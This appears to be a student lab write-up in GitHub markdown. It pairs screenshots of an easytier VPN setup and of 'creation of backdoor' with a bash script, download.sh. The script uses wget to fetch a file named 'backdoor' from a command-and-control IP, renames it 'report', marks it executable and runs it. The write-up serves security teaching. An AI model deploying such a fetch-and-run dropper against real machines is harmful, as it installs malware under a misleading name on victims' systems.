<img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="image" />
Image showing part 1 requirements, obtaining christopher-lavalette-easyteir.service and moving it to the correct path

<img width="2547" height="780" alt="image" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" />
Image showing the two easytier-cli peers

Part 2
<img width="1781" height="633" alt="image" src="https://github.com/user-attachments/assets/2c20dcd7-39ea-4b4a-8931-2a10383c5121" />
Screenshot showing the creation of backdoor 

<img width="558" height="334" alt="image" src="https://github.com/user-attachments/assets/a3687d24-1578-4316-9e8d-99d89dc2b937" />

```bash

#!/bin/bash

echo "[+] Downloading report..."
wget http://184.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x report
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi

```
The "download.sh" script that downloads the file hosted on the C2 server called "backdoor" and renames it to "report" on the container.